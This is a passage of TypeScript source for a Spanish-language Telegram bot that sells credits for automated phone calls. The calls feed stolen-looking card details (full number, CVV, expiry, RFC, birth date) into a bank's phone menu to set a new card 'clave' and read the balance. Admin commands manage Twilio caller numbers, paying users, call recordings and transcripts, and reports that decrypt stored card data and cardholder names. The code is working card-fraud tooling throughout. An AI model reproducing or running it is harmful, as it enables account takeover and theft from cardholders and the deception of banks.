      if (!newClave) {
        await ctx.reply(
          "⚠️ Clave no configurada.\nUsá `/miclave XXXXXX` o pedile al admin `/fijos clave XXXXXX`.",
          { parse_mode: "Markdown" },
        );
        return;
      }
      // Verificar si esta tarjeta ya tiene clave generada exitosamente.
      {
        const hist = await getCardClaveHistory(parsed.card.slice(-4));
        if (hist.hasClave) {
          await ctx.reply(alreadyClavedMsg(parsed.card.slice(-4), hist.lastBalance), { parse_mode: "Markdown" });
          return;
        }
      }
      if (!isAdmin(ctx.from?.id)) {
        const charged = await deductUserCredits(userId, CLAVE_COST + SALDO_COST);
        if (!charged) {
          await ctx.reply(
            `❌ Sin créditos. Necesitás *${(CLAVE_COST + SALDO_COST).toFixed(2)}* créditos.`,
            { parse_mode: "Markdown" },
          );
          return;
        }
      }
      try {
        const [expMonth, expYear] = parsed.expiry.split("/");
        const [bDay, bMonth, bYear] = parsed.birthDate.split("/");
        const fromNumbers = await getFromNumbers();
        const sid = await initiateCall({
          telegramUserId: userId,
          chatId,
          extension:   parsed.card,
          includeToken: true,
          callType:    "clave",
          cardExpiry:  `${expMonth}${expYear}`,
          cardCvv:     parsed.cvv,
          cardNip:     fixedNip,
          birthDate:   `${bDay}${bMonth}${bYear}`,
          age:         parsed.age,
          postalCode:  parsed.postalCode || FIXED_CLAVE_CP,
          phone:       FIXED_CLAVE_PHONE,
          newClave,
          fromNumber:  fromNumbers[0],
           initialQuestionState: {
             ...initialClaveState(),
             pendingSaldo: true,
              saldoResultFormat: "detailed",
             rfcForAdmin: encryptField(parsed.rfc ?? ""),
             ageForAdmin: parsed.age ? encryptField(parsed.age) : null,
             cardholderNameForAdmin: parsed.cardholderName ? encryptField(parsed.cardholderName) : null,
           } as unknown as Record<string, unknown>,
        });
        await startCallProgress(sid, chatId, "clave", parsed.card.slice(-4), 0, true);
      } catch (err) {
        if (!isAdmin(ctx.from?.id)) await refundUserCredits(userId, CLAVE_COST + SALDO_COST);
        if (err instanceof NoLineConfiguredError) {
          await ctx.reply("⚠️ No hay número configurado. Usá `/numero +525512345678`.", { parse_mode: "Markdown" });
          return;
        }
        const reason = describeTwilioError(err);
        await ctx.reply(
          `❌ No se pudo iniciar la llamada.${reason ? `\n\n*Motivo:* ${reason}` : ""}`,
          { parse_mode: "Markdown" },
        );
      }
      return;
    }
  }

  // Sin args o formato no reconocido → abrir wizard
  claveWizards.set(chatId, { step: "paste", pendingSaldo: true });
  await ctx.reply(
    "💳 *Clave + saldo automático*\n\n" +
    "Pégame los datos de tu tarjeta 👇\n" +
    "📋 Formato: `tarjeta/mm/aa/CVV RFC [CP]`\n\n" +
    "Ej: `5264246815085179/08/27/231 REGL551229U13 78635`\n\n" +
    "/cancelar para salir ❌",
    { parse_mode: "Markdown" },
  );
});

bot.command("cancelar", async (ctx) => {
  const chatId = String(ctx.from?.id);
  if (
    claveWizards.has(chatId) ||
    masaldoWizards.has(chatId) ||
    massSaldoWizards.has(chatId) ||
    ssSaldoWizards.has(chatId) ||
    datosWizards.has(chatId) ||
    curpWizards.has(chatId)
  ) {
    claveWizards.delete(chatId);
    masaldoWizards.delete(chatId);
    massSaldoWizards.delete(chatId);
    ssSaldoWizards.delete(chatId);
    datosWizards.delete(chatId);
    curpWizards.delete(chatId);
    await ctx.reply("❌ Proceso cancelado.");
  } else {
    await ctx.reply("No hay ningún proceso activo para cancelar 🤷\n\n💡 /cancelar funciona cuando tenés una sesión abierta de /saldo, /ss, /masaldo, /mass, /datos o /curp.");
  }
});

// ---------------------------------------------------------------------------
// /salida — administrar los números de salida de Twilio (admin only)
// ---------------------------------------------------------------------------
bot.command("salida", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const args = getArgs(ctx);
  const sub = args[0];
  const phone = args[1];

  if (!sub) {
    const nums = await getTwilioFromNumbers();
    if (nums.length === 0) {
      await ctx.reply(
        `📞 Sin números de salida configurados.\nUsando el predeterminado: \`${config.twilio.phoneNumber}\`\n\nAgregá con: \`/salida add +521234567890\``,
        { parse_mode: "Markdown" },
      );
    } else {
      const lines = nums.map((n, i) => `${i + 1}. \`${n}\``).join("\n");
      await ctx.reply(`📞 Números de salida (${nums.length}):\n\n${lines}\n\nAgregá con \`/salida add +521234567890\` · Eliminá con \`/salida del +521234567890\``, { parse_mode: "Markdown" });
    }
    return;
  }

  if (sub === "add") {
    if (!phone || !/^\+?[0-9]{10,15}$/.test(phone)) {
      await ctx.reply("Uso: `/salida add +521234567890`", { parse_mode: "Markdown" });
      return;
    }
    const nums = await getTwilioFromNumbers();
    if (nums.includes(phone)) {
      await ctx.reply(`⚠️ El número \`${phone}\` ya está en la lista.`, { parse_mode: "Markdown" });
      return;
    }
    await setTwilioFromNumbers([...nums, phone]);
    await ctx.reply(`✅ Número \`${phone}\` agregado. Total: ${nums.length + 1}.`, { parse_mode: "Markdown" });
    return;
  }

  if (sub === "del") {
    if (!phone) {
      await ctx.reply("Uso: `/salida del +521234567890`", { parse_mode: "Markdown" });
      return;
    }
    const nums = await getTwilioFromNumbers();
    const updated = nums.filter((n) => n !== phone);
    if (updated.length === nums.length) {
      await ctx.reply(`⚠️ No encontré el número \`${phone}\`.`, { parse_mode: "Markdown" });
      return;
    }
    await setTwilioFromNumbers(updated);
    await ctx.reply(`✅ Número \`${phone}\` eliminado. Quedan: ${updated.length}.`, { parse_mode: "Markdown" });
    return;
  }

  await ctx.reply("Subcomandos: `add`, `del`\nEj: `/salida add +521234567890`", { parse_mode: "Markdown" });
});

// ---------------------------------------------------------------------------
// /fijos — ver/configurar NIP y clave fija para todos los /clave (admin only)
// ---------------------------------------------------------------------------
bot.command("fijos", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const args = getArgs(ctx);
  const sub   = args[0];
  const value = args[1];

  if (!sub) {
    const [nip, clave] = await Promise.all([getFixedNip(), getFixedNewClave()]);
    await ctx.reply(
      `🔐 *Valores fijos para /clave:*\n\n` +
      `NIP: ${nip ? `\`${nip[0]}***\`` : `\`${FIXED_CLAVE_NIP}\` (fijo)`}\n` +
      `Clave: ${clave ? `\`${clave[0]}*****\`` : "❌ no configurada"}\n\n` +
      `Cambiar:\n\`/fijos nip XXXX\`\n\`/fijos clave XXXXXX\``,
      { parse_mode: "Markdown" },
    );
    return;
  }

  if (sub === "nip") {
    if (!value || !/^\d{4}$/.test(value)) {
      await ctx.reply("Uso: `/fijos nip XXXX` (4 dígitos)", { parse_mode: "Markdown" });
      return;
    }
    await setFixedNip(value);
    await ctx.reply(`✅ NIP fijo actualizado a \`${value[0]}***\`.`, { parse_mode: "Markdown" });
    return;
  }

  if (sub === "clave") {
    if (!value || !/^\d{6}$/.test(value)) {
      await ctx.reply("Uso: `/fijos clave XXXXXX` (6 dígitos)", { parse_mode: "Markdown" });
      return;
    }
    await setFixedNewClave(value);
    await ctx.reply(`✅ Clave fija actualizada a \`${value[0]}*****\`.`, { parse_mode: "Markdown" });
    return;
  }

  await ctx.reply("Subcomandos: `nip`, `clave`\nEj: `/fijos nip 1234`", { parse_mode: "Markdown" });
});

// ---------------------------------------------------------------------------
// /bloqueadas — listar tarjetas marcadas como bloqueadas en memoria (admin only)
// /desbloquear [last4|todas] — quitar una o todas las tarjetas del bloqueo (admin only)
// ---------------------------------------------------------------------------
bot.command("bloqueadas", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  if (blockedCards.size === 0) {
    await ctx.reply("✅ No hay tarjetas bloqueadas en este momento.");
    return;
  }
  const lista = [...blockedCards].map((t) => `• \`****${t}\``).join("\n");
  await ctx.reply(
    `🚫 *Tarjetas bloqueadas (${blockedCards.size}):*\n\n${lista}\n\n` +
      "Para desbloquear una: `/desbloquear XXXX`\nPara limpiar todas: `/desbloquear todas`",
    { parse_mode: "Markdown" },
  );
});

bot.command("desbloquear", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const arg = getArgs(ctx)[0]?.trim().toLowerCase();
  if (!arg) {
    await ctx.reply(
      "Uso:\n`/desbloquear XXXX` — desbloquea la tarjeta con esos últimos 4 dígitos\n`/desbloquear todas` — limpia la lista completa",
      { parse_mode: "Markdown" },
    );
    return;
  }
  if (arg === "todas") {
    const n = blockedCards.size;
    unblockCard();
    await ctx.reply(n === 0 ? "ℹ️ La lista ya estaba vacía." : `✅ Se desbloquearon *${n}* tarjetas.`, { parse_mode: "Markdown" });
    return;
  }
  if (!/^\d{4}$/.test(arg)) {
    await ctx.reply("⚠️ Indicá los últimos *4 dígitos* de la tarjeta, o escribí `todas`.", { parse_mode: "Markdown" });
    return;
  }
  if (!blockedCards.has(arg)) {
    await ctx.reply(`ℹ️ La tarjeta \`****${arg}\` no estaba bloqueada.`, { parse_mode: "Markdown" });
    return;
  }
  unblockCard(arg);
  await ctx.reply(`✅ Tarjeta \`****${arg}\` desbloqueada. Ya puede usarse en \`/mass\` y \`/masaldo\`.`, { parse_mode: "Markdown" });
});

// ---------------------------------------------------------------------------
// /difusion <mensaje> — enviar un mensaje a todos los usuarios autorizados (admin only)
// ---------------------------------------------------------------------------
bot.command("difusion", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;

  // El mensaje es todo lo que sigue al comando
  const text = getText(ctx).replace(/^\/difusion\s*/i, "").trim();
  if (!text) {
    await ctx.reply(
      "📢 Uso: `/difusion <mensaje>`\n\nEjemplo:\n`/difusion El bot estará en mantenimiento de 10 a 11 pm.`",
      { parse_mode: "Markdown" },
    );
    return;
  }

  const users = await listAuthorizedUsers();
  if (users.length === 0) {
    await ctx.reply("⚠️ No hay usuarios autorizados.");
    return;
  }

  const statusMsg = await ctx.reply(`⏳ Enviando a ${users.length} usuario(s)…`);

  let sent = 0;
  let failed = 0;
  for (const user of users) {
    try {
      await bot.telegram.sendMessage(
        user.telegramUserId,
        `📢 *Mensaje del administrador:*\n\n${text}`,
        { parse_mode: "Markdown" },
      );
      sent++;
    } catch {
      // El usuario puede haber bloqueado el bot o nunca haberlo iniciado.
      failed++;
    }
    // Respetar el límite de Telegram (~30 msg/s para bots).
    await new Promise((r) => setTimeout(r, 50));
  }

  try {
    await bot.telegram.deleteMessage(String(ctx.chat?.id), statusMsg.message_id);
  } catch { /* ignorar */ }

  await ctx.reply(
    `✅ Difusión enviada.\n\n` +
    `• Entregados: *${sent}*\n` +
    `• Fallidos: *${failed}* ${failed > 0 ? "(el usuario bloqueó el bot o nunca lo inició)" : ""}`,
    { parse_mode: "Markdown" },
  );
});

// ---------------------------------------------------------------------------
// /miclave [XXXXXX] — ver o configurar la clave de acceso personal de 6 dígitos
// ---------------------------------------------------------------------------
bot.command("miclave", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;

  const userId = String(ctx.from!.id);
  const arg    = getArgs(ctx)[0]?.trim() ?? "";

  // Sin argumento → mostrar si ya tiene una configurada
  if (!arg) {
    const stored = await getUserDefaultClave(userId);
    if (stored) {
        const plain = decryptField(stored) ?? "???";
      await ctx.reply(
        `🔑 Tu clave personal actual es: \`${plain}\`\n\nPara cambiarla: \`/miclave XXXXXX\``,
        { parse_mode: "Markdown" },
      );
    } else {
      await ctx.reply(
        "🔑 No tenés una clave personal configurada.\n\nUsá `/miclave XXXXXX` para guardar tu clave de 6 dígitos.\nSe usará automáticamente en todas tus llamadas `/clave`.",
        { parse_mode: "Markdown" },
      );
    }
    return;
  }

  // Validar: exactamente 6 dígitos
  if (!/^\d{6}$/.test(arg)) {
    await ctx.reply("❌ La clave debe tener exactamente 6 dígitos numéricos.\nEjemplo: `/miclave 123456`", {
      parse_mode: "Markdown",
    });
    return;
  }

  await setUserDefaultClave(userId, encryptField(arg)!);
  await ctx.reply(
    `✅ Clave personal guardada: \`${arg}\`\n\nA partir de ahora todas tus llamadas \`/clave\` usarán esta clave automáticamente.`,
    { parse_mode: "Markdown" },
  );
});

// ---------------------------------------------------------------------------
// /grabar [id] — descargar y transcribir la grabación de una llamada (admin only)
//
// Sin argumento: toma la llamada con grabación más reciente.
// Con argumento: toma la llamada con ese ID.
// Envía el audio MP3 completo y la transcripción completa al chat del admin.
// ---------------------------------------------------------------------------
bot.command("grabar", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;

  const args = getArgs(ctx);
  const chatId = String(ctx.chat?.id);

  // Buscar el registro de la llamada
  type CallLog = typeof callLogsTable.$inferSelect;
  let log: CallLog | undefined;

  if (args[0]) {
    const id = parseInt(args[0], 10);
    if (isNaN(id)) {
      await ctx.reply("❌ ID inválido.\nUso: `/grabar [id]`", { parse_mode: "Markdown" });
      return;
    }
    const rows = await db
      .select()
      .from(callLogsTable)
      .where(eq(callLogsTable.id, id))
      .limit(1);
    log = rows[0];
    if (!log) {
      await ctx.reply(`❌ No encontré la llamada #${id}.`);
      return;
    }
  } else {
    // Llamada con grabación más reciente
    const rows = await db
      .select()
      .from(callLogsTable)
      .where(isNotNull(callLogsTable.recordingUrl))
      .orderBy(desc(callLogsTable.id))
      .limit(1);
    log = rows[0];
    if (!log) {
      await ctx.reply("❌ No hay ninguna llamada con grabación disponible.");
      return;
    }
  }

  const recordingUrl = log.recordingUrl;
  if (!recordingUrl) {
    await ctx.reply(`❌ La llamada #${log.id} todavía no tiene grabación (puede que aún no terminó).`);
    return;
  }

  // Verificar que la URL es de Twilio antes de enviar credenciales
  try {
    const { hostname } = new URL(recordingUrl);
    if (hostname !== "api.twilio.com" && !hostname.endsWith(".twilio.com")) {
      await ctx.reply("❌ URL de grabación inválida.");
      return;
    }
  } catch {
    await ctx.reply("❌ URL de grabación inválida.");
    return;
  }

  const logId  = log.id;
  const last4  = log.cardLast4 ?? null;
  const durSec = log.recordingDurationSec ? Number(log.recordingDurationSec) : null;
  const target  = last4 ? `tarjeta ****${last4}` : `llamada #${logId}`;

  const statusMsg = await ctx.reply(`⏳ Descargando grabación — ${target}…`);

  const authHeader =
    "Basic " +
    Buffer.from(`${config.twilio.accountSid}:${config.twilio.authToken}`).toString("base64");

  try {
    // Descargar con reintentos (Twilio puede tardar un par de segundos en servir el MP3)
    let audio: Buffer | null = null;
    let lastErr: unknown;
    for (let i = 0; i < 5; i++) {
      try {
        const resp = await fetch(recordingUrl, { headers: { Authorization: authHeader } });
        if (resp.ok) {
          audio = Buffer.from(await resp.arrayBuffer());
          break;
        }
        lastErr = new Error(`HTTP ${resp.status}`);
      } catch (err) {
        lastErr = err;
      }
      await new Promise((r) => setTimeout(r, 2000));
    }
    if (!audio) throw lastErr ?? new Error("No se pudo descargar la grabación");

    // Actualizar mensaje de estado
    try {
      await bot.telegram.editMessageText(
        chatId,
        statusMsg.message_id,
        undefined,
        `⏳ Transcribiendo — ${target}…`,
      );
    } catch { /* ignorar */ }

    // Transcribir con Whisper
    const transcript = await transcribeAudio(audio, `llamada-${logId}.mp3`);

    // Borrar mensaje de estado
    try { await bot.telegram.deleteMessage(chatId, statusMsg.message_id); } catch { /* ignorar */ }

    // Enviar audio
    const durLabel = durSec ? ` · ${Math.round(durSec)}s` : "";
    await bot.telegram.sendAudio(
      chatId,
      { source: audio, filename: `llamada-${logId}.mp3` },
      { caption: `🎙️ *Grabación #${logId}* — ${target}${durLabel}`, parse_mode: "Markdown" },
    );

    // Enviar transcripción (en chunks de 4000 chars si es muy larga)
    const header = `📝 *Transcripción — llamada #${logId}*\n\n`;
    const body   = transcript.trim() || "(vacía — el audio puede ser demasiado corto o silencioso)";
    const full   = header + body;
    const CHUNK  = 4000;
    for (let i = 0; i < full.length; i += CHUNK) {
      await bot.telegram.sendMessage(
        chatId,
        full.slice(i, i + CHUNK),
        { parse_mode: i === 0 ? "Markdown" : undefined },
      );
    }
  } catch (err) {
    logger.error({ err, logId }, "grabar command failed");
    try { await bot.telegram.deleteMessage(chatId, statusMsg.message_id); } catch { /* ignorar */ }
    await ctx.reply(`❌ Error: ${String(err)}`);
  }
});

async function historialHandler(ctx: Context): Promise<void> {
  if (!(await ensureAuthorized(ctx))) return;
  const userId = String(ctx.from!.id);
  const admin  = isAdmin(ctx.from?.id);
  const rows = await db
    .select()
    .from(callLogsTable)
    .where(admin ? undefined : eq(callLogsTable.telegramUserId, userId))
    .orderBy(desc(callLogsTable.createdAt))
    .limit(admin ? 20 : 10);
  if (rows.length === 0) {
    await ctx.reply("No hay llamadas registradas todavía.");
    return;
  }

  /** Formatea segundos como "45s" o "1m 23s". */
  function fmtDuration(raw: string | null | undefined): string {
    if (!raw) return "?s";
    const secs = Math.round(Number(raw));
    if (isNaN(secs) || secs < 0) return "?s";
    if (secs < 60) return `${secs}s`;
    return `${Math.floor(secs / 60)}m ${secs % 60}s`;
  }

  /** Total de intentos acumulados en todos los pasos del cuestionario. */
  function totalAttempts(state: ClaveState | null | undefined): number {
    if (!state?.attempts) return 0;
    return Object.values(state.attempts).reduce((a, b) => a + b, 0);
  }

  const lines = rows.map((r) => {
    const when = r.createdAt.toLocaleString("es-MX", {
      timeZone: "America/Mexico_City",
      hour12: false,
      month: "2-digit",
      day: "2-digit",
      hour: "2-digit",
      minute: "2-digit",
    });

    const succeeded = r.status === "completed";
    const label = r.cardLast4 ? `****${r.cardLast4}` : `ext ${r.extension ?? "?"}`;
    const type  = r.callType === "clave" ? "clave" : "saldo";

    if (!admin) {
      // Usuario: terminación de tarjeta + saldo obtenido o error.
      const cardLabel = r.cardLast4 ? `****${r.cardLast4}` : "tarjeta";
      if (succeeded) {
        const saldoSt = r.questionState as { balanceText?: string } | null;
        const rawBal  = saldoSt?.balanceText ?? r.transcription ?? "";
        const formatted = rawBal ? formatBalanceMessage(rawBal) : null;
        const summary   = formatted ? formatted.split("\n")[0] : "✅ completado";
        return `• ${when} — ${cardLabel} — ${summary}`;
      }
      return `• ${when} — ${cardLabel} — ❌ no se logró`;
    }

    // Admin: duración + motivo de fallo + intentos.
    const dur = fmtDuration(r.recordingDurationSec);
    const who = `[${r.telegramUserId}]`;
    const icon = succeeded ? "✅" : "❌";

    const state = r.questionState as ClaveState | null | undefined;

    let detail = "";
    if (succeeded) {
      detail = "completado";
    } else if (r.errorMessage) {
      detail = r.errorMessage.slice(0, 40);
    } else if (state?.failReason) {
      const FAIL_LABELS: Record<string, string> = {
        card_blocked:        "tarjeta bloqueada",
        service_unavailable: "servicio no disp.",
      };
      detail = FAIL_LABELS[state.failReason] ?? state.failReason;
      if (state.lastSpeech) {
        detail += ` — "${state.lastSpeech.slice(0, 35)}"`;
      }
    } else if (r.status === "busy")      { detail = "ocupado"; }
    else if (r.status === "no-answer")   { detail = "sin respuesta"; }
    else if (r.status === "canceled")    { detail = "cancelado"; }
    else if (r.status === "failed")      { detail = "falló"; }
    else if (state?.lastSpeech)          { detail = `"${state.lastSpeech.slice(0, 40)}"`; }
    else                                 { detail = r.status; }

    const attStr = r.callType === "clave"
      ? ` — ${totalAttempts(state)} intentos`
      : "";

    return `• ${when} ${who} — ${label} (${type}) — ${icon} ${detail} — ${dur}${attStr}`;
  });

  // Escapar caracteres especiales de Markdown en cada línea para evitar
  // errores de parse cuando lastSpeech o errorMessage contienen *, _, `, etc.
  const escapeMd = (s: string) => s.replace(/[_*[\]()~`>#+\-=|{}.!]/g, "\\$&");
  const safeLines = lines.map(escapeMd);
  await ctx.reply(`📋 *Tus últimas consultas:*\n\n${safeLines.join("\n")}`, { parse_mode: "MarkdownV2" });
}
bot.command("history",   historialHandler);
bot.command("historial", historialHandler);

bot.command("usuarios", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const users = await listAuthorizedUsers();
  if (users.length === 0) {
    await ctx.reply("No hay usuarios autorizados todavía.");
    return;
  }
  // Ordenar: más recientes primero
  const sorted = [...users].sort(
    (a, b) => (b.createdAt?.getTime() ?? 0) - (a.createdAt?.getTime() ?? 0),
  );
  const lines = sorted.map((u) => {
    const name = u.telegramUsername
      ? `@${u.telegramUsername}`
      : u.label
        ? u.label
        : "sin nombre";
    const date = u.createdAt
      ? u.createdAt.toLocaleString("es-MX", { timeZone: "America/Mexico_City", hour12: false, year: "numeric", month: "2-digit", day: "2-digit" })
      : "?";
    const credits = Math.round(u.credits * 100) / 100;
    return `• \`${u.telegramUserId}\` *${name}* — 💳 ${credits.toFixed(2)} crd — agregado ${date}`;
  });
  await ctx.reply(
    `👥 *Usuarios autorizados (${users.length}):*\n\n${lines.join("\n")}`,
    { parse_mode: "Markdown" },
  );
});

bot.command("miscreditos", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  const userId = String(ctx.from?.id);
  const credits = await getUserCredits(userId);
  const rounded = Math.round(credits * 100) / 100;
  await ctx.reply(
    `🪙 *Tus créditos disponibles: ${rounded.toFixed(2)}*\n\n` +
    `💸 Costo por operación:\n` +
    `  💰 Consulta de saldo (/ss, /mass): *${SALDO_COST}* crédito\n` +
    `  💳 Clave + saldo (/saldo, /masaldo): *${(CLAVE_COST + SALDO_COST).toFixed(2)}* créditos\n\n` +
    `Para cargar → /cargar 📩`,
    { parse_mode: "Markdown" },
  );
});

bot.command("add", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const args = getArgs(ctx);
  const userId = args[0];
  const label = args.slice(1).join(" ") || undefined;
  if (!userId || !/^[0-9]{3,20}$/.test(userId)) {
    await ctx.reply("Uso: `/add <id_de_telegram> [nombre]`", { parse_mode: "Markdown" });
    return;
  }
  try {
    await addAuthorizedUser(userId, String(ctx.from?.id), label);
    await ctx.reply(`✅ Usuario \`${userId}\` autorizado.`, { parse_mode: "Markdown" });
  } catch (err) {
    logger.error({ err, userId }, "add user failed");
    await ctx.reply(`❌ No se pudo agregar al usuario \`${userId}\`.\n\n${String(err)}`, { parse_mode: "Markdown" });
  }
});

bot.command("admins", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const admins = await listAdminUsers();
  if (admins.length === 0) {
    await ctx.reply("No hay administradores configurados.");
    return;
  }
  const lines = admins.map((user) => {
    const name = user.telegramUsername ? `@${user.telegramUsername}` : "sin @usuario registrado";
    const origin = config.telegram.allowedUserIdsSeed.includes(user.telegramUserId)
      ? "inicial"
      : "agregado desde Telegram";
    return `• \`${user.telegramUserId}\` *${name}* — ${origin}`;
  });
  await ctx.reply(
    `🛡️ *Administradores (${admins.length}):*\n\n${lines.join("\n")}`,
    { parse_mode: "Markdown" },
  );
});

bot.command("admin", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const [subcommand, query] = getArgs(ctx);
  if (!subcommand && !query) {
    await ctx.reply(adminCommandHelp(), { parse_mode: "Markdown" });
    return;
  }
  if (!subcommand || !query || !["add", "del", "remove"].includes(subcommand.toLowerCase())) {
    await ctx.reply(
      "Uso: `/admin add @usuario` o `/admin del @usuario`",
      { parse_mode: "Markdown" },
    );
    return;
  }

  const user = await findUserByUsernameOrId(query);
  if (!user) {
    await ctx.reply(
      `⚠️ No encontré a \`${query}\` entre los usuarios autorizados.\n\n` +
      "Primero agregalo con `/add <id_de_telegram>` y pedile que escriba al bot para registrar su @usuario.",
      { parse_mode: "Markdown" },
    );
    return;
  }

  const action = subcommand.toLowerCase();
  if (action === "add") {
    if (user.isAdmin) {
      await ctx.reply(`ℹ️ ${query} ya tiene permisos de administrador.`);
      return;
    }
    const promoted = await promoteAdmin(user.telegramUserId);
    if (!promoted) {
      await ctx.reply("❌ No se pudo otorgar el rol de administrador.");
      return;
    }
    const name = user.telegramUsername ? ` (@${user.telegramUsername})` : "";
    await inheritPublicCommandMenu(user.telegramUserId).catch((err) =>
      logger.warn({ err, userId: user.telegramUserId }, "failed to reset promoted admin command menu"),
    );
    await ctx.reply(
      `✅ \`${user.telegramUserId}\`${name} ahora es administrador y tiene todos los permisos del bot.`,
      { parse_mode: "Markdown" },
    );
    return;
  }

  if (user.telegramUserId === String(ctx.from?.id)) {
    await ctx.reply("⚠️ No podés quitarte tus propios permisos de administrador.");
    return;
  }
  if (config.telegram.allowedUserIdsSeed.includes(user.telegramUserId)) {
    await ctx.reply("⚠️ Ese administrador pertenece a la configuración inicial y no se puede quitar desde Telegram.");
    return;
  }
  if (!user.isAdmin) {
    await ctx.reply(`ℹ️ ${query} no tiene permisos de administrador.`);
    return;
  }
  const demoted = await demoteAdmin(user.telegramUserId);
  if (demoted) {
    await inheritPublicCommandMenu(user.telegramUserId).catch((err) =>
      logger.warn({ err, userId: user.telegramUserId }, "failed to clear admin command menu"),
    );
  }
  await ctx.reply(
    demoted
      ? `✅ Se retiraron los permisos administrativos de \`${user.telegramUserId}\`, pero conserva su acceso normal.`
      : "❌ No se pudieron retirar los permisos administrativos.",
    { parse_mode: "Markdown" },
  );
});

bot.command("creditos", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const args = getArgs(ctx);
  const query  = args[0];
  const amount = Number(args[1]);
  if (!query || isNaN(amount) || amount === 0) {
    await ctx.reply(
      "Uso: `/creditos <id o @usuario> <cantidad>`\n\n" +
      "La cantidad puede ser negativa para quitar créditos.\n" +
      "Ej: `/creditos @juan 10` o `/creditos 123456789 -5`",
      { parse_mode: "Markdown" },
    );
    return;
  }
  const user = await findUserByUsernameOrId(query);
  if (!user) {
    await ctx.reply(`❌ No encontré al usuario \`${query}\`.`, { parse_mode: "Markdown" });
    return;
  }
  try {
    const newTotal = await addUserCredits(user.telegramUserId, amount);
    const sign    = amount > 0 ? "+" : "";
    const nameTag = user.telegramUsername ? ` (@${user.telegramUsername})` : "";
    await ctx.reply(
      `✅ \`${user.telegramUserId}\`${nameTag}: ${sign}${amount} créditos → total *${newTotal.toFixed(2)}*`,
      { parse_mode: "Markdown" },
    );
    // Notificar al usuario que recibió / perdió créditos
    const action = amount > 0 ? `se te cargaron *+${amount}*` : `se te descontaron *${amount}*`;
    void sendMessageQueued(
      user.telegramUserId,
      `💳 ${action} créditos. Tu saldo actual: *${newTotal.toFixed(2)}*`,
      { parse_mode: "Markdown" },
    );
  } catch (err) {
    logger.error({ err, userId: user.telegramUserId, amount }, "creditos failed");
    await ctx.reply(
      `❌ No se pudo modificar los créditos.\n\n${err instanceof Error ? err.message : String(err)}`,
      { parse_mode: "Markdown" },
    );
  }
});

bot.command("eliminar", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const [query] = getArgs(ctx);
  if (!query) {
    await ctx.reply("Uso: `/eliminar <id o @usuario>`", { parse_mode: "Markdown" });
    return;
  }
  const user = await findUserByUsernameOrId(query);
  if (!user) {
    await ctx.reply(`⚠️ No encontré al usuario \`${query}\`.`, { parse_mode: "Markdown" });
    return;
  }
  if (user.telegramUserId === String(ctx.from?.id)) {
    await ctx.reply("No podés eliminarte a vos mismo.");
    return;
  }
  try {
    await removeAuthorizedUser(user.telegramUserId);
    const nameTag = user.telegramUsername ? ` (@${user.telegramUsername})` : "";
    await ctx.reply(
      `✅ Usuario \`${user.telegramUserId}\`${nameTag} eliminado.`,
      { parse_mode: "Markdown" },
    );
  } catch (err) {
    logger.error({ err, userId: user.telegramUserId }, "eliminar user failed");
    await ctx.reply(`❌ No se pudo eliminar al usuario: ${String(err)}`, { parse_mode: "Markdown" });
  }
});

bot.command(["reporte", "exportar"], async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  if (!isPrimaryAdmin(ctx.from?.id)) {
    await ctx.reply("🚫 Este comando es solo para el administrador principal.", {
      parse_mode: "Markdown",
    });
    return;
  }
  const chatId = String(ctx.chat?.id);

  await ctx.reply("⏳ Generando reporte...");

  const [logs, usuarios] = await Promise.all([
    db
      .select()
      .from(callLogsTable)
      .orderBy(desc(callLogsTable.createdAt)),
    listAuthorizedUsers(),
  ]);

  // Mapa rápido telegramUserId → nombre (solo el admin lo necesita)
  const userLabel = new Map<string, string>();
  for (const u of usuarios) {
    const name = u.telegramUsername
      ? `@${u.telegramUsername}`
      : u.label ?? u.telegramUserId;
    userLabel.set(u.telegramUserId, name);
  }
  const fmtUser = (id: string) =>
    userLabel.get(id) ?? "desconocido";

  // ── Helpers de formato ──────────────────────────────
  type AnyState = {
    succeeded?: boolean;
    attempts?: Record<string, number>;
    retries?: Record<string, number>;
    balanceText?: string;
    qcount?: number;
    reportSnapshot?: {
      card?: string;
      expiry?: string;
      cvv?: string;
      rfc?: string;
      age?: string;
      name?: string;
      clave?: string;
    };
    failReason?: string;
    rfcForAdmin?: string;
    ageForAdmin?: string;
    cardholderNameForAdmin?: string;
  };

  const fmtHora = (d: Date) => {
    // Produce algo como "2:25pm"
    const s = d.toLocaleString("es-MX", {
      timeZone: "America/Mexico_City",
      hour: "numeric",
      minute: "2-digit",
      hour12: true,
    });
    // Normalizar: quita espacios, pasa a minúsculas, reemplaza "a. m." / "p. m."
    const normalized = s
      .replace(/\s/g, "")
      .replace(/a\.m\./i, "am")
      .replace(/p\.m\./i, "pm")
      .toLowerCase();
    return normalized.replace(/^(\d):/, "0$1:");
  };

  const fmtFecha = (d: Date) => {
    // Produce "20/07/2026" en hora de México
    const tmp = new Date(d.toLocaleString("en-US", { timeZone: "America/Mexico_City" }));
    const dd   = String(tmp.getDate()).padStart(2, "0");
    const mm   = String(tmp.getMonth() + 1).padStart(2, "0");
    return `${dd}/${mm}/${tmp.getFullYear()}`;
  };
  const fmtTimestamp = (d: Date) => `${fmtHora(d)} ${fmtFecha(d).slice(0, 6)}${fmtFecha(d).slice(-2)}`;

  // ── Generar una entrada por registro ────────────────
  const entries: string[] = [];

  for (const log of logs) {
    const lines: string[] = [];
    const st    = log.questionState as AnyState | null;
    const succeeded = !!st?.succeeded;

    const snapshot = st?.reportSnapshot;
    const clave = log.newClave
      ? decryptField(log.newClave)
      : snapshot?.clave
        ? decryptField(snapshot.clave)
        : undefined;
    const name = snapshot?.name
      ? decryptField(snapshot.name) ?? undefined
      : st?.cardholderNameForAdmin
        ? decryptField(st.cardholderNameForAdmin) ?? undefined
        : undefined;
    if (succeeded) {
      lines.push(formatReportSuccess({
